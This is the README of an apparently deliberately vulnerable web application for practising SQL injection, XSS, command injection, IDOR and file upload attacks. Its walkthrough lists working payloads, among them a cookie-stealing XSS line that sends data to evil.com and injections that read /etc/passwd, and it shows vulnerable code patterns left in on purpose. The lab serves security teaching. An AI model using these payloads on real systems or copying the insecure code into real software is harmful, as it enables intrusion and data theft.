# VULN-LAB 🔓

> **Web 安全漏洞學習與練習平台**

⚠️ **警告**：此專案僅供教育目的，請勿用於非法活動或部署到公開網路！

## 📋 功能特色

包含五種經典 Web 漏洞的練習環境：

| 漏洞類型 | 說明 | 頁面路徑 |
|---------|------|----------|
| SQL Injection | 登入繞過、資料提取 | `/pages/sqli.html` |
| XSS | Stored/Reflected 跨站腳本 | `/pages/xss.html` |
| Command Injection | 系統命令注入 | `/pages/cmdi.html` |
| IDOR | 越權存取其他用戶資料 | `/pages/idor.html` |
| File Upload | 任意檔案上傳 | `/pages/upload.html` |

## 🛠️ 環境需求

- [Docker](https://www.docker.com/get-started) (20.10+)
- [Docker Compose](https://docs.docker.com/compose/install/) (v2+)

## 🚀 快速啟動

```bash
# 1. 克隆專案
git clone https://github.com/YOUR_USERNAME/vuln-lab.git
cd vuln-lab

# 2. 啟動所有服務
docker-compose up -d

# 3. 等待 MySQL 初始化完成 (約 30 秒)
docker-compose logs -f mysql

# 4. 開啟瀏覽器
# http://localhost:8080
```

## 🔧 服務架構

```
┌──────────────────────────────────────────────┐
│                   Browser                     │
│              http://localhost:8080            │
└────────────────────┬─────────────────────────┘
                     │
┌────────────────────▼─────────────────────────┐
│                  Nginx                        │
│            (Reverse Proxy)                    │
│   /        → Frontend (Static Files)          │
│   /api     → Backend (Node.js)               │
│   /uploads → Uploaded Files                   │
└──────┬────────────────────────────┬──────────┘
       │                            │
┌──────▼──────┐            ┌───────▼───────┐
│   Frontend  │            │    Backend    │
│   (HTML/    │            │   (Express)   │
│  Bootstrap) │            │   Port 3000   │
└─────────────┘            └───────┬───────┘
                                   │
                           ┌───────▼───────┐
                           │     MySQL     │
                           │   Port 3306   │
                           └───────────────┘
```

## 📁 目錄結構

```
vuln-lab/
├── docker-compose.yml    # Docker Compose 配置
├── README.md
├── frontend/             # 前端靜態檔案
│   ├── index.html
│   ├── css/style.css
│   └── pages/
│       ├── sqli.html
│       ├── xss.html
│       ├── cmdi.html
│       ├── idor.html
│       └── upload.html
├── backend/              # Node.js 後端
│   ├── Dockerfile
│   ├── package.json
│   ├── server.js
│   ├── routes/
│   │   ├── auth.js       # SQLi 漏洞
│   │   ├── comments.js   # XSS 漏洞
│   │   ├── tools.js      # Command Injection
│   │   ├── users.js      # IDOR 漏洞
│   │   └── upload.js     # File Upload 漏洞
│   └── db/init.sql
├── nginx/
│   ├── Dockerfile
│   └── nginx.conf
└── uploads/              # 上傳檔案目錄
```

---

## 🎯 漏洞利用指南 (Walkthrough)

### 1. SQL Injection

**位置**: `/pages/sqli.html` → `/api/auth/login`

**漏洞代碼**:
```javascript
const query = `SELECT * FROM users WHERE username='${username}' AND password='${password}'`;
```

**攻擊方式**:

| Payload | 說明 |
|---------|------|
| `' OR '1'='1` | 登入繞過 (任意用戶) |
| `admin'--` | 繞過密碼驗證，以 admin 登入 |
| `' UNION SELECT 1,2,3,4,5,6,7--` | Union 注入探測欄位數 |

**測試步驟**:
1. 在用戶名輸入 `' OR '1'='1`
2. 密碼隨便填
3. 點擊登入，觀察是否成功繞過

---

### 2. Cross-Site Scripting (XSS)

**位置**: `/pages/xss.html` → `/api/comments`

**漏洞代碼**:
```javascript
// 儲存時未過濾
await db.execute('INSERT INTO comments (username, content) VALUES (?, ?)', [username, content]);

// 顯示時未編碼
list.innerHTML = data.comments.map(c => `<div>${c.content}</div>`).join('');
```

**攻擊方式**:

| Payload | 說明 |
|---------|------|
| `<script>alert('XSS')</script>` | 基本彈窗 |
| `<img src=x onerror="alert(document.cookie)">` | 事件觸發 |
| `<svg onload="fetch('http://evil.com?c='+document.cookie)">` | Cookie 竊取 |

**測試步驟**:
1. 在留言內容輸入 `<script>alert('XSS')</script>`
2. 發表留言
3. 重新載入頁面，觀察是否執行 JavaScript

---

### 3. Command Injection

**位置**: `/pages/cmdi.html` → `/api/tools/ping`

**漏洞代碼**:
```javascript
const pingCmd = `ping -c 4 ${host}`;
exec(pingCmd, callback);
```

**攻擊方式**:

| 系統 | Payload | 說明 |
|------|---------|------|
| Linux | `127.0.0.1; whoami` | 串接命令 |
| Linux | `127.0.0.1 && cat /etc/passwd` | 讀取系統檔案 |
| Windows | `127.0.0.1 & dir` | 列出目錄 |
| Windows | `127.0.0.1 \| type C:\Windows\win.ini` | 讀取檔案 |

**測試步驟**:
1. 在目標主機輸入 `127.0.0.1; whoami`
2. 點擊執行 Ping
3. 觀察輸出是否包含額外命令的結果

---

### 4. IDOR (Insecure Direct Object Reference)

**位置**: `/pages/idor.html` → `/api/users/:id`

**漏洞代碼**:
```javascript
// 沒有授權檢查，直接根據 URL 中的 ID 返回資料
const [rows] = await db.query('SELECT * FROM users WHERE id = ?', [id]);
res.json({ success: true, user: rows[0] });
```

**攻擊方式**:
1. 正常請求自己的資料: `GET /api/users/1`
2. 修改 ID 存取其他用戶: `GET /api/users/2`, `GET /api/users/3`...
3. 使用迴圈遍歷所有用戶

**測試步驟**:
1. 在用戶 ID 輸入 `1`，查看資料
2. 修改為 `2`, `3`, `4`
3. 注意 `secret_note` 欄位包含敏感資訊

**預設用戶**:
| ID | 用戶名 | Secret Note |
|----|--------|-------------|
| 1 | admin | FLAG{admin_secret_note_12345} |
| 2 | alice | My secret: I love cats |
| 3 | bob | My secret: Bank PIN is 1234 |
| 4 | charlie | My secret: WiFi password is qwerty |

---

### 5. Unrestricted File Upload

**位置**: `/pages/upload.html` → `/api/upload`

**漏洞代碼**:
```javascript
// 沒有檔案類型驗證、沒有大小限制
const upload = multer({ storage: storage });
```

**攻擊方式**:

| 攻擊 | 步驟 |
|------|------|
| HTML XSS | 上傳包含 `<script>` 的 .html 檔案 |
| Web Shell | 上傳 .php / .jsp 檔案 (需伺服器支援) |
| 覆蓋 | 上傳同名檔案覆蓋現有檔案 |

**測試步驟**:
1. 建立一個 `test.html` 檔案，內容為:
   ```html
   <script>alert('Uploaded XSS')</script>
   ```
2. 上傳該檔案
3. 點擊「檢視」開啟上傳的檔案
4. 觀察是否執行 JavaScript

---

## 🔒 修復建議

各漏洞的修復方式已在後端程式碼的註解中詳細說明，請參考:

- `backend/routes/auth.js` - 使用參數化查詢
- `backend/routes/comments.js` - 輸入過濾 + 輸出編碼
- `backend/routes/tools.js` - 使用 execFile + 白名單驗證
- `backend/routes/users.js` - Session 驗證 + 權限檢查
- `backend/routes/upload.js` - 檔案類型白名單 + 重新命名

---

## 📝 常用指令

```bash
# 啟動服務
docker-compose up -d

# 查看日誌
docker-compose logs -f

# 停止服務
docker-compose down

# 重建並啟動 (修改程式碼後)
docker-compose up -d --build

# 清除資料 (包含 MySQL 資料)
docker-compose down -v
```

## 🐛 故障排除

**MySQL 連線失敗**:
```bash
# 等待 MySQL 完全啟動
docker-compose logs mysql | grep "ready for connections"
```

**埠號被佔用**:
```bash
# 修改 docker-compose.yml 中的 ports
ports:
  - "9090:80"  # 改用其他埠號
```

---

## 📚 學習資源

- [OWASP Top 10](https://owasp.org/www-project-top-ten/)
- [PortSwigger Web Security Academy](https://portswigger.net/web-security)
- [HackTheBox](https://www.hackthebox.com/)
- [TryHackMe](https://tryhackme.com/)

---

**Happy Hacking! 🎓**
